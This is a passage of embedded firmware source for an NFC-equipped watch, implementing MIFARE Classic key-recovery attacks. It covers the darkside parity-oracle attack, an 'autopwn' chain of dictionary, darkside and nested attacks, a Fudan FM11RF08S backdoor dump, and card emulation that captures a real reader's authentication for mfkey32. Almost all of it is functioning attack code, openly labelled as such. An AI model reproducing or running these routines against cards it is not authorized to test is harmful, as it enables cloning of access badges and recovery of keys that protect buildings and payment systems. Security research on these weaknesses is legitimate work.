     * is manual parity (PAR_TX_NONE) — byte-aligned 72-bit, the proven-OK reader-side case. */
    static constexpr uint32_t kFlagsAuth =
        (uint32_t)RFAL_TXRX_FLAGS_CRC_TX_AUTO  | (uint32_t)RFAL_TXRX_FLAGS_CRC_RX_KEEP  |
        (uint32_t)RFAL_TXRX_FLAGS_NFCIP1_OFF   | (uint32_t)RFAL_TXRX_FLAGS_AGC_ON       |
        (uint32_t)RFAL_TXRX_FLAGS_PAR_RX_KEEP  | (uint32_t)RFAL_TXRX_FLAGS_PAR_TX_AUTO  |
        (uint32_t)RFAL_TXRX_FLAGS_NFCV_FLAG_AUTO;
    static constexpr uint32_t kFlagsEnc =
        (uint32_t)RFAL_TXRX_FLAGS_CRC_TX_MANUAL | (uint32_t)RFAL_TXRX_FLAGS_CRC_RX_KEEP |
        (uint32_t)RFAL_TXRX_FLAGS_NFCIP1_OFF    | (uint32_t)RFAL_TXRX_FLAGS_AGC_ON      |
        (uint32_t)RFAL_TXRX_FLAGS_PAR_RX_KEEP   | (uint32_t)RFAL_TXRX_FLAGS_PAR_TX_NONE |
        (uint32_t)RFAL_TXRX_FLAGS_NFCV_FLAG_AUTO;
    static constexpr uint32_t kFwt = rfalConvMsTo1fc(20U);

    /* Power-cycle the field so a weak/static PRNG re-seeds the SAME nonce, then WUPA + SELECT.
     * Robust variant (retries + settle): some clones wake slowly after a cold power-down. */
    if (!darkside_fresh_select(ctx->dev)) return false;

    /* AUTH -> plaintext tag nonce nt (4 bytes + parity = 36 packed bits = 5 bytes). Give the just-
     * selected card a brief moment before the raw AUTH (a slow clone may not be ready the instant
     * SELECT returns), and surface the exact failure if it still won't hand over a nonce. */
    vTaskDelay(pdMS_TO_TICKS(2));
    uint8_t  authReq[2] = { ctx->authCmd, ctx->blockNo };
    uint8_t  rxNt[5]    = {0};
    uint16_t actLen     = 0;
    ReturnCode rc = s_reader->rfalTransceiveBlockingTxRx(
        authReq, 2, rxNt, 5, &actLen, kFlagsAuth, kFwt);
    if ((rc != ERR_NONE && rc != ERR_INCOMPLETE_BYTE) || actLen < 4) {
        ESP_LOGW(TAG, "  darkside: re-select OK but AUTH(cmd 0x%02X blk %u) got no nonce (rc=%d actLen=%u)",
                 (unsigned)ctx->authCmd, (unsigned)ctx->blockNo, (int)rc, (unsigned)actLen);
        return false;
    }
    *nt_out = darkside_unpack_nt(rxNt);

    /* {nr}{ar} (8 bytes, MSB-first) with the 8 chosen parity bits -> 4-bit encrypted NACK / silence. */
    uint8_t data[8] = {
        (uint8_t)(nr >> 24), (uint8_t)(nr >> 16), (uint8_t)(nr >> 8), (uint8_t)nr,
        (uint8_t)(ar >> 24), (uint8_t)(ar >> 16), (uint8_t)(ar >> 8), (uint8_t)ar,
    };
    uint8_t parr[8];
    for (int i = 0; i < 8; i++) parr[i] = (uint8_t)((par >> i) & 1U);   /* bit i -> byte i parity */
    uint8_t packed[9];
    darkside_pack_nrar(data, parr, packed);

    uint8_t  rxNack[2] = {0};
    uint16_t nackLen   = 0;
    rc = s_reader->rfalTransceiveBlockingTxRx(packed, 9, rxNack, 2, &nackLen, kFlagsEnc, kFwt);
    if (nackLen >= 1 && (rc == ERR_NONE || rc == ERR_INCOMPLETE_BYTE)) {
        *nack_out = true;  *ks_out = (uint8_t)(rxNack[0] & 0x0F);
    } else {
        *nack_out = false; *ks_out = 0;
    }
    return true;
}

/* Why darkside stopped — so the caller can report a specific, PM3-style verdict instead of a vague
 * "no key". Mirrors the distinctions `hf mf darkside` makes: a hardened PRNG, a weak PRNG that leaks
 * no parity oracle (not vulnerable), a partial/flaky capture, or an actual solve. */
typedef enum {
    DS_VERDICT_SOLVED = 0,   /* key recovered + verified on-card                                    */
    DS_VERDICT_HARD_PRNG,    /* tag nonce won't settle across power-cycles -> hardened PRNG         */
    DS_VERDICT_NO_LEAK,      /* weak/stable nonce but card never NACKed -> no parity oracle (immune) */
    DS_VERDICT_PARTIAL,      /* some NACKs but never a full 8-variant set -> inconclusive/flaky      */
    DS_VERDICT_SOLVE_FAIL,   /* full NACK set captured but solver/verify didn't converge            */
    DS_VERDICT_LINK_LOST,    /* lost the card before any set could be attempted                     */
} ds_verdict_t;

static bool classic_darkside(const rfalNfcDevice *dev, uint8_t key_out[6], uint8_t *auth_cmd_out,
                             ds_verdict_t *verdict_out)
{
    if (verdict_out) *verdict_out = DS_VERDICT_LINK_LOST;
    if (s_mf1 == NULL || s_reader == NULL || dev->nfcid == NULL || dev->nfcidLen < 4U) return false;

    darkside_rf_ctx ctx;
    ctx.dev              = dev;
    ctx.authDev          = *dev;
    ctx.authDev.nfcid    = dev->nfcid + (dev->nfcidLen - 4U);
    ctx.authDev.nfcidLen = 4U;
    ctx.authCmd          = RFAL_MF1_AUTH_KEY_A;
    ctx.blockNo          = 0;

    uint32_t uid = 0;
    for (int i = 0; i < 4; i++)
        uid = (uid << 8) | ctx.authDev.nfcid[i];

    nocsif_darkside_collection_t *col = (nocsif_darkside_collection_t *)
        heap_caps_calloc(1, sizeof(nocsif_darkside_collection_t), MALLOC_CAP_SPIRAM);
    if (!col) { publish_readout("Darkside: out of memory."); return false; }

    ds_verdict_t verdict = DS_VERDICT_LINK_LOST;   /* default: nothing got attempted             */
    int  best_nacks = 0;                           /* most NACKs any one set leaked (for PARTIAL) */
    bool solved     = false;

    for (int round = 0; round < 2 && !solved; round++) {
        publish_readout("Darkside: probing the card nonce\xE2\x80\xA6");
        nocsif_darkside_result_t cr = nocsif_darkside_collect(
            uid, ctx.blockNo, ctx.authCmd, darkside_rf_send, &ctx, col, NULL, NULL);

        if (cr == NOCSIF_DARKSIDE_HARD_PRNG) {
            verdict = DS_VERDICT_HARD_PRNG;
            ESP_LOGW(TAG, "  darkside: nonce won't settle -> hardened PRNG (not darkside-vulnerable)");
            break;
        }

        /* How much of the parity oracle did the card actually leak? col holds every set attempted. */
        int maxn = 0;
        for (int i = 0; i < col->n_sets; i++)
            if (col->sets[i].n_nacks > maxn) maxn = col->sets[i].n_nacks;
        if (maxn > best_nacks) best_nacks = maxn;

        if (cr != NOCSIF_DARKSIDE_OK) {
            if (col->n_sets == 0) {                 /* card dropped during the nonce probe          */
                verdict = DS_VERDICT_LINK_LOST;
                ESP_LOGW(TAG, "  darkside: lost the card during the nonce probe (round %d)", round);
                break;
            }
            if (maxn == 0) {
                /* Weak/stable nonce (NOT hardened) yet 0 parity NACKs over a full variant-0 sweep. Either
                 * the card has no usable parity oracle (the PM3 "16-bit PRNG, unexpected behaviour" case —
                 * NOT darkside-vulnerable) or it slipped off the antenna mid-sweep. Disambiguate with a
                 * fresh select: still present -> genuinely no oracle; gone -> we lost the link. Terminal. */
                if (nfca_fresh_select(dev)) {
                    verdict = DS_VERDICT_NO_LEAK;
                    ESP_LOGW(TAG, "  darkside: weak PRNG but 0 parity NACKs over a full sweep -> no oracle (not vulnerable)");
                } else {
                    verdict = DS_VERDICT_LINK_LOST;
                    ESP_LOGW(TAG, "  darkside: 0 NACKs and card no longer present -> link lost mid-sweep");
                }
                break;
            }
            verdict = DS_VERDICT_PARTIAL;           /* leaked some, never a full set -> inconclusive */
            ESP_LOGW(TAG, "  darkside: partial NACK set (best %d/%d) -> re-collecting (round %d)",
                     best_nacks, NOCSIF_DARKSIDE_VARIANTS, round);
            continue;
        }

        for (int i = 0; i < col->n_sets; i++)
            ESP_LOGW(TAG, "  darkside: set %d collected (%d nacks)", i, col->sets[i].n_nacks);

        publish_readout("Darkside: solving\xE2\x80\xA6");
        nocsif_darkside_result_t res = nocsif_darkside_solve(col, key_out, NULL, NULL);
        if (res != NOCSIF_DARKSIDE_OK) {
            verdict = DS_VERDICT_SOLVE_FAIL;
            ESP_LOGW(TAG, "  darkside: solver %d, re-collecting", (int)res);
            continue;
        }

        verdict = DS_VERDICT_SOLVE_FAIL;   /* have a candidate key; upgrade to SOLVED only once verified */
        /* Forward-verify the recovered key against the real card before trusting it. */
        if (nfca_fresh_select(dev)) {
            rfalMf1CryptoState st;
            if (s_mf1->authenticate(&st, &ctx.authDev, ctx.blockNo, key_out, ctx.authCmd) == ERR_NONE) {
                ESP_LOGW(TAG, "  darkside: key VERIFIED %02X%02X%02X%02X%02X%02X",
                         key_out[0], key_out[1], key_out[2], key_out[3], key_out[4], key_out[5]);
                *auth_cmd_out = ctx.authCmd;
                verdict = DS_VERDICT_SOLVED;
                solved  = true;
            } else {
                ESP_LOGW(TAG, "  darkside: solved key failed on-card verify, re-collecting");
            }
        }
    }

    if (verdict_out) *verdict_out = verdict;
    heap_caps_free(col);
    return solved;
}

/* Direct darkside (bridge `test darkside`): fire the TL16 parity-oracle recovery STRAIGHT at the
 * presented MIFARE Classic, skipping autopwn's big-dictionary grind so the attack itself can be
 * exercised and iterated quickly on-card. On success the recovered key is learned into the dictionary
 * so a following read/autopwn opens the card. Runs on the worker inside identify_and_read under the SD
 * lock — the same context as classic_autopwn's phase 1.5. */
static void classic_darkside_run(const rfalNfcDevice *dev, nocsif_nfc_info_t *in)
{
    (void)in;
    if (s_mf1 == NULL || dev->nfcid == NULL || dev->nfcidLen < 4U) {
        publish_status("err");
        publish_readout("Darkside needs a MIFARE Classic UID.");
        return;
    }

    ESP_LOGW(TAG, "==== NFC DARKSIDE (TL16, direct) ====  UID %u-byte", (unsigned)dev->nfcidLen);
    s_autopwn_active = true;                 /* one detect buzz now, one long buzz at the end */
    nfc_recovery_feedback(false);

    uint8_t dsKey[6] = {0};
    uint8_t dsCmd    = RFAL_MF1_AUTH_KEY_A;
    ds_verdict_t verdict = DS_VERDICT_LINK_LOST;
    bool    ok       = classic_darkside(dev, dsKey, &dsCmd, &verdict);
    if (ok) {
        bool was_new = false;
        nocsif_keydict_learn(dsKey, &was_new);
        char msg[96];
        snprintf(msg, sizeof msg,
                 "Darkside: key %02X%02X%02X%02X%02X%02X (Key %c)%s",
                 dsKey[0], dsKey[1], dsKey[2], dsKey[3], dsKey[4], dsKey[5],
                 (dsCmd == RFAL_MF1_AUTH_KEY_B) ? 'B' : 'A',
                 was_new ? " \xE2\x80\x94 learned" : "");
        publish_status("ok");
        publish_readout(msg);
        ESP_LOGW(TAG, "  DARKSIDE done: %s", msg);
    } else {
        /* Report the SPECIFIC reason, the way `hf mf darkside` does, not a vague "no key". */
        const char *rd;
        switch (verdict) {
            case DS_VERDICT_HARD_PRNG:
                rd = "Darkside: hardened PRNG \xE2\x80\x94 not vulnerable (needs a reader-side attack).";
                break;
            case DS_VERDICT_NO_LEAK:
                rd = "Darkside: weak PRNG but no parity-NACK leak \xE2\x80\x94 not vulnerable. Try nested with a known key.";
                break;
            case DS_VERDICT_PARTIAL:
                rd = "Darkside: only a partial NACK set \xE2\x80\x94 inconclusive (coupling/timing). Re-tap and retry.";
                break;
            case DS_VERDICT_SOLVE_FAIL:
                rd = "Darkside: captured the oracle but no key converged \xE2\x80\x94 re-tap and retry.";
                break;
            case DS_VERDICT_LINK_LOST:
            default:
                rd = "Darkside: lost the card \xE2\x80\x94 hold it steady on the antenna and retry.";
                break;
        }
        publish_status("err");
        publish_readout(rd);
        ESP_LOGW(TAG, "  DARKSIDE done: no key (verdict %d)", (int)verdict);
    }
    ESP_LOGW(TAG, "====================================");
    s_autopwn_active = false;
    nfc_recovery_feedback(true);
}

/* TL18 — autopwn: chain the on-watch solvers (dictionary -> nested) against a presented MIFARE Classic,
 * then assemble the full key set into the read dump. Honest about the darkside (TL16) / hardnested (TL5)
 * gap — those are NOT on this hardware, so autopwn reports them missing rather than faking a step.
 * Bounded (classic_dump + classic_nested_recover each carry their own wall budget) and fail-safe (nested
 * forward-verifies every candidate). Runs on the worker inside identify_and_read, under the SD lock. */
static void classic_autopwn(const rfalNfcDevice *dev, nocsif_nfc_info_t *in)
{
    memset(&s_autopwn, 0, sizeof s_autopwn);
    s_autopwn_state = (int)NOCSIF_NFC_AUTOPWN_RUNNING;

    if (s_mf1 == NULL || dev->nfcid == NULL || dev->nfcidLen < 4U) {
        snprintf(s_autopwn.verdict, sizeof s_autopwn.verdict, "Autopwn needs a MIFARE Classic UID.");
        s_autopwn_state = (int)NOCSIF_NFC_AUTOPWN_NOCARD;
        publish_readout(s_autopwn.verdict);
        return;
    }

    /* #4 — a card is on the reader and the run is starting: buzz (detect). s_autopwn_active silences the
     * internal nested phase's own cue so the owner gets one detect now + one long buzz at completion. */
    s_autopwn_active = true;
    nfc_recovery_feedback(false);

    ESP_LOGW(TAG, "==== NFC AUTOPWN (TL18) ====  dict mode=%s (%d keys)",
             nocsif_keydict_mode_str(), nocsif_keydict_count());

    /* Phase 1 — dictionary attack across every sector with the BIG tier (custom+std+ext+KD_BIG, the
     * full ~2475-key Momentum/Proxmark default list). This is the EXPLICIT, user-initiated recover, so
     * it draws the big dictionary + the 60 s budget; the per-tap auto read keeps the small fast set. */
    publish_readout("Autopwn: dictionary attack\xE2\x80\xA6");
    s_dump_big_tier = true;
    int dict = classic_dump(dev, in);
    s_dump_big_tier = false;
    s_autopwn.sectors_total = in->mf_sectors_total;
    s_autopwn.dict_sectors  = (uint8_t)(dict < 0 ? 0 : dict);
    s_autopwn.sectors_found = s_autopwn.dict_sectors;
    ESP_LOGW(TAG, "  phase 1 dictionary: %u/%u sectors", s_autopwn.dict_sectors, s_autopwn.sectors_total);

    bool complete = (s_autopwn.sectors_total > 0 && s_autopwn.sectors_found >= s_autopwn.sectors_total);

    /* Phase 1.5 — darkside: when no dictionary key worked, try the parity oracle to get a
     * first key from zero knowledge, then re-dump so nested has an anchor.  Only viable on
     * weak-PRNG cards (most Classic 1K); hardened cards skip cleanly. */
    bool darkside_ran = false;
    if (!complete && s_autopwn.dict_sectors == 0) {
        publish_readout("Autopwn: darkside on the first sector\xE2\x80\xA6");
        darkside_ran = true;
        uint8_t dsKey[6] = {0};
        uint8_t dsCmd = RFAL_MF1_AUTH_KEY_A;
        if (classic_darkside(dev, dsKey, &dsCmd, NULL)) {
            bool was_new = false;
            nocsif_keydict_learn(dsKey, &was_new);
            ESP_LOGW(TAG, "  phase 1.5 darkside: recovered key, re-scanning dictionary");
            publish_readout("Autopwn: darkside key found, re-scanning\xE2\x80\xA6");
            s_dump_big_tier = true;
            int dict2 = classic_dump(dev, in);
            s_dump_big_tier = false;
            s_autopwn.sectors_total = in->mf_sectors_total;
            s_autopwn.dict_sectors  = (uint8_t)(dict2 < 0 ? 0 : dict2);
            s_autopwn.sectors_found = s_autopwn.dict_sectors;
            complete = (s_autopwn.sectors_total > 0 && s_autopwn.sectors_found >= s_autopwn.sectors_total);
        } else {
            ESP_LOGW(TAG, "  phase 1.5 darkside: no key recovered");
        }
    }

    /* Phase 2 — nested on the sectors the dictionary missed, IF we have an anchor (>=1 known) + gaps.
     * classic_nested_recover re-anchors on a dictionary-known sector, characterises the nonce, and only
     * proceeds when the PRNG distance is stable (TL1 caveat) — otherwise it reports and stops, which we
     * surface honestly. It splices any recovered key into the read dump's sector trailers. */
    if (!complete && s_autopwn.dict_sectors >= 1) {
        publish_readout("Autopwn: nested on the remaining sectors\xE2\x80\xA6");
        classic_nested_recover(dev, in);
        s_autopwn.nested_ran     = true;
        s_autopwn.nested_sectors = s_nested.sectors_recovered;
        s_autopwn.sectors_found  = (uint8_t)(s_autopwn.dict_sectors + s_autopwn.nested_sectors);
        in->mf_sectors_found     = s_autopwn.sectors_found;   /* reflect the full recovery on the read card */
        if (s_nested_state == (int)NOCSIF_NFC_NESTED_NOMEM) {
            snprintf(s_autopwn.verdict, sizeof s_autopwn.verdict,
                     "Autopwn: low memory for the nested solver \xC2\xB7 free some + retry.");
            s_autopwn_state = (int)NOCSIF_NFC_AUTOPWN_NOMEM;
            publish_readout(s_autopwn.verdict);
            ESP_LOGW(TAG, "========================================");
            s_autopwn_active = false;
            nfc_recovery_feedback(true);               /* #4 run ended (out of memory) — long buzz */
            return;
        }
        complete = (s_autopwn.sectors_total > 0 && s_autopwn.sectors_found >= s_autopwn.sectors_total);
    }
    s_autopwn.complete = complete;

    /* Verdict — honest about which solvers ran and the darkside/hardnested gap. */
    int missing = (int)s_autopwn.sectors_total - (int)s_autopwn.sectors_found;
    if (complete) {
        snprintf(s_autopwn.verdict, sizeof s_autopwn.verdict,
                 "Autopwn: all %u sectors recovered (dict %u + nested %u).",
                 s_autopwn.sectors_total, s_autopwn.dict_sectors, s_autopwn.nested_sectors);
    } else if (s_autopwn.dict_sectors == 0) {
        snprintf(s_autopwn.verdict, sizeof s_autopwn.verdict,
                 darkside_ran
                     ? "Autopwn: no key (dictionary + darkside) \xC2\xB7 hardnested not on-watch \xE2\x80\x94 offload."
                     : "Autopwn: no dictionary key opened a sector \xC2\xB7 hardnested not on-watch \xE2\x80\x94 offload.");
    } else {
        snprintf(s_autopwn.verdict, sizeof s_autopwn.verdict,
                 "Autopwn: %u/%u keys (dict %u + nested %u), %d left \xC2\xB7 hardnested not on-watch.",
                 s_autopwn.sectors_found, s_autopwn.sectors_total,
                 s_autopwn.dict_sectors, s_autopwn.nested_sectors, missing);
    }
    s_autopwn_state = (int)NOCSIF_NFC_AUTOPWN_DONE;
    publish_readout(s_autopwn.verdict);
    ESP_LOGW(TAG, "  AUTOPWN done: %u/%u (dict %u + nested %u)%s",
             s_autopwn.sectors_found, s_autopwn.sectors_total,
             s_autopwn.dict_sectors, s_autopwn.nested_sectors, complete ? " COMPLETE" : "");
    ESP_LOGW(TAG, "========================================");
    s_autopwn_active = false;
    nfc_recovery_feedback(true);                       /* #4 run complete — the owner's long buzz */
}

/* ---- Fudan FM11RF08S / FM11RF08 — backdoor dump + static-nested recovery -----------------
 *
 * Orchestration lives in nfc_fm11rf08s.c (pure C, reuses nocsif_nested_solve); the RF
 * primitives it needs are exposed here as extern "C" shims so the orchestration file never
 * pulls in rfal_mf1.h. s_fm11_cur_dev scopes the "active device" one classic_fm11_run uses. */

static_assert(sizeof(nocsif_fm11_cstate_t) == sizeof(rfalMf1CryptoState),
              "fm11 crypto-state ABI mismatch");

extern "C" bool nocsif_nfc_fm11_rf_backdoor_auth(uint8_t block_no, uint8_t auth_cmd,
                                                 const uint8_t key[6],
                                                 nocsif_fm11_cstate_t *state)
{
    if (s_mf1 == NULL || s_fm11_cur_dev == NULL || state == NULL) { return false; }
    const rfalNfcDevice *dev = s_fm11_cur_dev;
    if (dev->nfcid == NULL || dev->nfcidLen < 4U) { return false; }
    rfalNfcDevice authDev = *dev;
    authDev.nfcid    = dev->nfcid + (dev->nfcidLen - 4U);   /* CRYPTO1 key diversifier = last 4 UID bytes */
    authDev.nfcidLen = 4U;
    if (!nfca_fresh_select(dev)) { return false; }
    rfalMf1CryptoState st;
    if (s_mf1->authenticate(&st, &authDev, block_no, key, auth_cmd) != ERR_NONE) { return false; }
    state->odd  = st.odd;
    state->even = st.even;
    return true;
}

extern "C" bool nocsif_nfc_fm11_rf_nested_auth(nocsif_fm11_cstate_t *state,
                                               uint8_t target_block, uint8_t target_auth_cmd,
                                               uint32_t *nt_enc, uint8_t par[4])
{
    if (s_mf1 == NULL || state == NULL || nt_enc == NULL || par == NULL) { return false; }
    rfalMf1CryptoState st = { state->odd, state->even };
    uint32_t enc = 0U;
    uint8_t  pbuf[4] = {0};
    ReturnCode r = s_mf1->authenticateNested(&st, target_block, target_auth_cmd, &enc, pbuf);
    if (r != ERR_NONE) { return false; }
    state->odd  = st.odd;
    state->even = st.even;
    *nt_enc = enc;
    memcpy(par, pbuf, 4);
    return true;
}

extern "C" bool nocsif_nfc_fm11_rf_decode_nt(const uint8_t key[6], uint32_t uid, uint32_t nt_enc,
                                             uint32_t *nt_plain)
{
    if (key == NULL || nt_plain == NULL) { return false; }
    return RfalMf1Class::decodeNestedNonce(key, uid, nt_enc, nt_plain);
}

extern "C" bool nocsif_nfc_fm11_rf_read_block(nocsif_fm11_cstate_t *state, uint8_t block_no,
                                              uint8_t out[16])
{
    if (s_mf1 == NULL || state == NULL || out == NULL) { return false; }
    rfalMf1CryptoState st = { state->odd, state->even };
    if (s_mf1->readBlock(&st, block_no, out) != ERR_NONE) { return false; }
    state->odd  = st.odd;
    state->even = st.even;
    return true;
}

extern "C" void nocsif_nfc_fm11_rf_stage_key(uint8_t sector, uint8_t slot, const uint8_t key[6])
{
    if (key == NULL) { return; }
    /* Splice into the dump image's sector trailer (Key A = bytes 0..5, Key B = bytes 10..15),
     * same layout classic_dump / classic_nested_recover use. */
    int16_t fb = RfalMf1Class::sectorFirstBlock(sector);
    uint8_t cnt = RfalMf1Class::sectorBlockCount(sector);
    if (fb >= 0 && cnt > 0 && s_dump != NULL) {
        uint16_t toff = (uint16_t)(fb + cnt - 1) * RFAL_MF1_BLOCK_LEN;
        if (slot == NOCSIF_NFC_KEY_SLOT_A && (size_t)(toff + 6) <= s_dump_len) {
            memcpy(s_dump + toff, key, 6);
        } else if (slot == NOCSIF_NFC_KEY_SLOT_B && (size_t)(toff + 16) <= s_dump_len) {
            memcpy(s_dump + toff + 10, key, 6);
        }
    }
    /* K2 — stage for the post-unlock auto-fold into the active dictionary + the bound record. */
    nfc_key_stage(sector, slot, key);
}

extern "C" void nocsif_nfc_fm11_rf_stage_block(uint8_t block_no, const uint8_t *data, uint8_t len)
{
    if (data == NULL || s_dump == NULL) { return; }
    uint32_t off = (uint32_t)block_no * RFAL_MF1_BLOCK_LEN;
    if (off + len > s_dump_cap) { return; }
    memcpy(s_dump + off, data, len);
    if (off + len > s_dump_len) { s_dump_len = off + len; }
}

extern "C" void nocsif_nfc_fm11_rf_yield(void)
{
    vTaskDelay(1);   /* feed IDLE0 / task-WDT across the long trial + solve loops */
}

/* FM11 driver: scope s_fm11_cur_dev, derive uid32, run the backdoor flow. If the card is not
 * a Fudan clone (NOCSIF_FM11_NONE), FALL BACK to the normal dictionary dump path so the
 * bridge's `nfc fm11` on an ordinary MIFARE Classic still yields a readable image. */
static void classic_fm11_run(const rfalNfcDevice *dev, nocsif_nfc_info_t *in)
{
    if (s_mf1 == NULL) { return; }
    if (dev->nfcid == NULL || dev->nfcidLen < 4U) {
        publish_readout("FM11: bad UID.");
        return;
    }
    rfalNfcDevice authDev = *dev;
    authDev.nfcid    = dev->nfcid + (dev->nfcidLen - 4U);
    authDev.nfcidLen = 4U;
    uint32_t uid = 0U;
    if (!RfalMf1Class::getUid32(&authDev, &uid)) {
        publish_readout("FM11: bad UID.");
        return;
    }
    /* Ensure the ST25R3916 is in NFC-A poll mode so the field cycles inside nfca_fresh_select
     * re-select the card (same pattern classic_dump / classic_nested_recover use). */
    s_nfc->rfalNfcaPollerInitialize();

    /* Size the dump buffer to 4K; backdoor_dump stages blocks via the shim. */
    if (in->mem_bytes && s_dump != NULL) {
        uint16_t totalBytes = (uint16_t)in->mem_bytes;
        if (totalBytes > s_dump_cap) { totalBytes = (uint16_t)s_dump_cap; }
        memset(s_dump, 0, totalBytes);
        s_dump_len = totalBytes;
    }

    publish_readout("FM11RF08S backdoor flow\xE2\x80\xA6");
    s_fm11_cur_dev = dev;
    nocsif_fm11_result_t res;
    nocsif_fm11_backdoor_t bd = nocsif_nfc_fm11_run(uid, in->mem_bytes ? in->mem_bytes : 1024u, &res);
    s_fm11_cur_dev = NULL;
    s_fm11_res = res;

    if (bd == NOCSIF_FM11_NONE) {
        /* Not a Fudan clone — fall back to the normal dictionary dump path. */
        ESP_LOGW(TAG, "FM11: no backdoor accepted; falling back to dictionary dump");
        classic_dump(dev, in);
        return;
    }

    /* Reflect the backdoor dump + recovery on the shared info row (so the clone-grade read
     * summary shows the same sectors_found / read_blocks it does for a dictionary dump). */
    in->mf_sectors_total = res.sectors_total;
    in->mf_sectors_found = (uint8_t)(res.sectors_dumped + res.sectors_recovered);
    in->read_blocks      = res.blocks_read;
    if (res.sectors_dumped > 0) { in->writable = 1; }
    publish_readout(res.verdict);
}

/* P1 — reader-auth capture (bridge `test capture`). Put the ST25R3916 into NFC-A LISTEN mode
 * emulating a MIFARE Classic 1K (ATQA 04 00, SAK 08) and log every frame a real reader sends once it
 * anticollides + selects us, up to and including its first application command — the CRYPTO1 AUTH
 * (0x60 = Key A / 0x61 = Key B). The watch does NOT energize the field here: it waits for the
 * reader's field (card-emulation / listen mode, which has never run on this unit before — this is the
 * foundation hardware checkpoint). Anticollision + SELECT are handled by the chip's PASSIVE_TARGET
 * engine from the loaded UID, so firmware only has to reach ACTIVE_A and read the FIFO.
 *
 * This is step one of mfkey32: P2 will answer the AUTH with a chosen plaintext nonce `nt` and capture
 * the reader's encrypted {nr}{ar}; P3 solves the sector key from those. Serial-log + bridge readout
 * only; nothing is stored and no card is modified. Holds the shared SPI3 lock for its window (like the
 * AAT / nested probes) — a deliberate, owner-initiated diagnostic. */
/* P2 — reply to the reader's AUTH with tag nonce `nt`, then try to capture the reader's encrypted
 * {nr}{ar}. Returns true (and fills *nr_enc/*ar_enc, big-endian) only if a response came back. The
 * firmware turnaround from observing the AUTH (t_auth_us) to issuing the reply is recorded in *lat_us
 * — the number that matters for the timing finding. Bounded by fwt, so the worst case is ERR_TIMEOUT
 * (no capture), never a hang.
 *
 * THE HARD PART / the finding: a MIFARE card must answer the AUTH within ~86 us (the ISO14443A PICC
 * frame-delay grid). This firmware services the ST25R3916 by POLLING its IRQ register over the shared
 * SPI3 bus (no IRQ line, no ISR — see nfc.cpp header + gotcha-nfc-worker-spi-psram-stack-panic): the
 * listen worker runs on a ~2 ms cadence, and even a tight busy-poll must still SPI-read the IRQ, SPI-
 * read the FIFO, build the reply, and SPI-issue the transceive before FDT expires. That turnaround is
 * ~1-2 orders of magnitude past 86 us, so a strict reader has already abandoned the exchange by the
 * time the chip would transmit — *lat_us captures exactly how far past. A compliant reply would need a
 * hardware IRQ line + a tight ISR that pre-arms the FIFO, which this firmware deliberately does not
 * have. A lenient/software reader with a generous receive window may still complete, which is why we
 * attempt it and keep whatever {nr}{ar} comes back.
 *
 * CRYPTO1 {nr}{ar} carries ENCRYPTED (non-standard) parity, so we keep the raw parity bits
 * (PAR_RX_KEEP) to avoid a parity-check abort and unpack the 72 bits ourselves (9 bits/byte, LSB
 * first — the same packing rfal_mf1.cpp's reader path uses). The nonce reply carries standard parity
 * and no CRC. */
static bool answer_auth_and_capture(RfalRfST25R3916Class *r, uint32_t nt,
                                    uint32_t *nr_enc, uint32_t *ar_enc,
                                    uint16_t *lat_us, int64_t t_auth_us)
{
    uint8_t  tx[4] = { (uint8_t)(nt >> 24), (uint8_t)(nt >> 16), (uint8_t)(nt >> 8), (uint8_t)nt };
    uint8_t  rx[32];
    uint16_t rxLen = 0;        /* rfalTransceiveBlockingTxRx converts this to BYTES on return */

    const uint32_t flags = (uint32_t)RFAL_TXRX_FLAGS_CRC_TX_MANUAL   /* nonce has no CRC          */
                         | (uint32_t)RFAL_TXRX_FLAGS_CRC_RX_KEEP     /* {nr}{ar} has no CRC       */
                         | (uint32_t)RFAL_TXRX_FLAGS_PAR_TX_AUTO     /* standard parity on nonce  */
                         | (uint32_t)RFAL_TXRX_FLAGS_PAR_RX_KEEP     /* keep reader's enc parity  */
                         | (uint32_t)RFAL_TXRX_FLAGS_AGC_ON;

    r->rfalSetFDTListen(1172);    /* ~86 us ISO14443A PICC FDT — best-effort grid alignment for the reply */
    int64_t t_issue = esp_timer_get_time();
    ReturnCode rr = r->rfalTransceiveBlockingTxRx(tx, (uint16_t)sizeof tx, rx, (uint16_t)sizeof rx,
                                                  &rxLen, flags, rfalConvMsTo1fc(20));
    int64_t lat = t_issue - t_auth_us;
    if (lat < 0) { lat = 0; }
    *lat_us = (uint16_t)(lat > 65535 ? 65535 : lat);

    if (rr != ERR_NONE) {
        ESP_LOGW(TAG, "  P2 reply: no {nr}{ar} (rr=%d; fw turnaround %lld us vs ~86 us FDT)",
                 (int)rr, (long long)lat);
        return false;
    }

    /* Unpack the reader's 8 data bytes. With PAR_RX_KEEP the stream is 9 bits/byte (8 data LSB-first
     * + 1 parity); accept both that (>= 9 B) and a parity-stripped 8-byte form, for hardware variance. */
    uint8_t d[8];
    if (rxLen >= 9) {
        for (int i = 0; i < 8; i++) {
            uint8_t v = 0;
            for (int b = 0; b < 8; b++) {
                uint16_t bit = (uint16_t)(i * 9 + b);
                v |= (uint8_t)(((rx[bit >> 3] >> (bit & 7)) & 1u) << b);
            }
            d[i] = v;
        }
    } else if (rxLen >= 8) {
        for (int i = 0; i < 8; i++) { d[i] = rx[i]; }
    } else {
        ESP_LOGW(TAG, "  P2 reply: short reader response (%u B) — not a full {nr}{ar}", rxLen);
        return false;
    }

    *nr_enc = (uint32_t)d[0] << 24 | (uint32_t)d[1] << 16 | (uint32_t)d[2] << 8 | (uint32_t)d[3];
    *ar_enc = (uint32_t)d[4] << 24 | (uint32_t)d[5] << 16 | (uint32_t)d[6] << 8 | (uint32_t)d[7];
    ESP_LOGW(TAG, "  P2 reply OK: nt=%08lX {nr}=%08lX {ar}=%08lX (fw turnaround %lld us)",
             (unsigned long)nt, (unsigned long)*nr_enc, (unsigned long)*ar_enc, (long long)lat);
    return true;
}

static void classic_reader_capture(void)
{
    RfalRfST25R3916Class *r = s_reader;
    if (r == NULL || s_nfc == NULL) {
        s_cap_state = (int)NOCSIF_NFC_CAP_ERROR;
        publish_readout("Capture: NFC not ready.");
        return;
    }

    /* Reset the UI-polled result for this run (the request fn also does this; redo it so a direct
     * call is safe too). s_cap is written live below so the Capture Reader screen tracks progress. */
    memset(&s_cap, 0, sizeof s_cap);
    memcpy(s_cap.uid, s_cap_uid, sizeof s_cap.uid);
    s_cap.auth_sector = -1;
    s_cap.window_ms   = 12000;
    s_cap_state       = (int)NOCSIF_NFC_CAP_LISTENING;

    rfalLmConfPA confA;
    memset(&confA, 0, sizeof confA);
    confA.nfcidLen    = RFAL_LM_NFCID_LEN_04;
